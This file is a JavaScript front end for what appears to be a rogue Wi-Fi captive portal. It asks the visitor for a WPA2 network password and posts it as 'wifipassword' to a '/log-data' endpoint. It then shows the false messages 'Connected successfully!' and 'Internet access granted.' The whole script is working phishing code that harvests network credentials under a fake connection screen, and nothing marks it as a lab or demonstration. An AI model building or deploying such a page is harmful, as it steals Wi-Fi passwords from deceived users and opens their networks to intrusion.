document.addEventListener('DOMContentLoaded', () => {
    const form = document.getElementById('login-form');
    const passwordInput = document.getElementById('password');
    const togglePasswordBtn = document.getElementById('toggle-password');
    const submitBtn = document.getElementById('submit-btn');
    const statusMessage = document.getElementById('status-message');
    const container = document.querySelector('.container');

    let isConnected = false;

    // Toggle Password Visibility
    togglePasswordBtn.addEventListener('click', () => {
        const isHidden = passwordInput.getAttribute('type') === 'password';
        passwordInput.setAttribute('type', isHidden ? 'text' : 'password');
        togglePasswordBtn.textContent = isHidden ? 'Hide' : 'Show';
        togglePasswordBtn.setAttribute('aria-pressed', String(isHidden));
        togglePasswordBtn.setAttribute('aria-label', isHidden ? 'Hide password' : 'Show password');
    });

    // Safe JSON response parser for non-JSON error responses (e.g., 429/500/proxy errors)
    async function parseResponseBody(response) {
        const contentType = response.headers.get('content-type') || '';
        if (!contentType.includes('application/json')) {
            return {};
        }
        try {
            return await response.json();
        } catch {
            return {};
        }
    }

    // Handle Form Submission
    form.addEventListener('submit', async (e) => {
        e.preventDefault();
        if (isConnected) return;

        const password = passwordInput.value;

        // WPA2-PSK validation (8 to 63 characters)
        if (password.length < 8) {
            showError('Password must be at least 8 characters');
            shakeForm();
            return;
        }
        if (password.length > 63) {
            showError('Password must not exceed 63 characters');
            shakeForm();
            return;
        }

        setLoading(true);
        hideMessage();

        try {
            const response = await fetch('/log-data', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json'
                },
                body: JSON.stringify({ wifipassword: password })
            });

            const data = await parseResponseBody(response);

            if (response.ok) {
                isConnected = true;
                showSuccess('Connected successfully!');
                submitBtn.disabled = true;
                passwordInput.disabled = true;
                togglePasswordBtn.disabled = true;
                setTimeout(() => {
                    statusMessage.textContent = 'Internet access granted.';
                }, 1500);
                return;
            }

            if (response.status === 429) {
                const retryAfter = response.headers.get('retry-after');
                const waitHint = retryAfter ? ` Try again in ${retryAfter}s.` : '';
                showError((data.message || 'Too many attempts.') + waitHint);
                shakeForm();
                return;
            }

            showError(data.message || 'Incorrect password');
            passwordInput.value = '';
            shakeForm();
        } catch {
            showError('Connection error. Please try again.');
        } finally {
            setLoading(false, isConnected);
        }
    });

    function setLoading(isLoading, keepDisabled = false) {
        if (isLoading) {
            submitBtn.classList.add('loading');
            submitBtn.disabled = true;
            passwordInput.disabled = true;
        } else {
            submitBtn.classList.remove('loading');
            if (!keepDisabled) {
                submitBtn.disabled = false;
                passwordInput.disabled = false;
                passwordInput.focus();
            }
        }
    }

    function showError(message) {
        statusMessage.textContent = message;
        statusMessage.className = 'status-message error';
    }

    function showSuccess(message) {
        statusMessage.textContent = message;
        statusMessage.className = 'status-message success';
    }

    function hideMessage() {
        statusMessage.className = 'status-message';
        statusMessage.textContent = '';
    }

    function shakeForm() {
        container.classList.remove('shake');
        void container.offsetWidth; // Trigger reflow
        container.classList.add('shake');

        setTimeout(() => {
            container.classList.remove('shake');
        }, 500);
    }
});
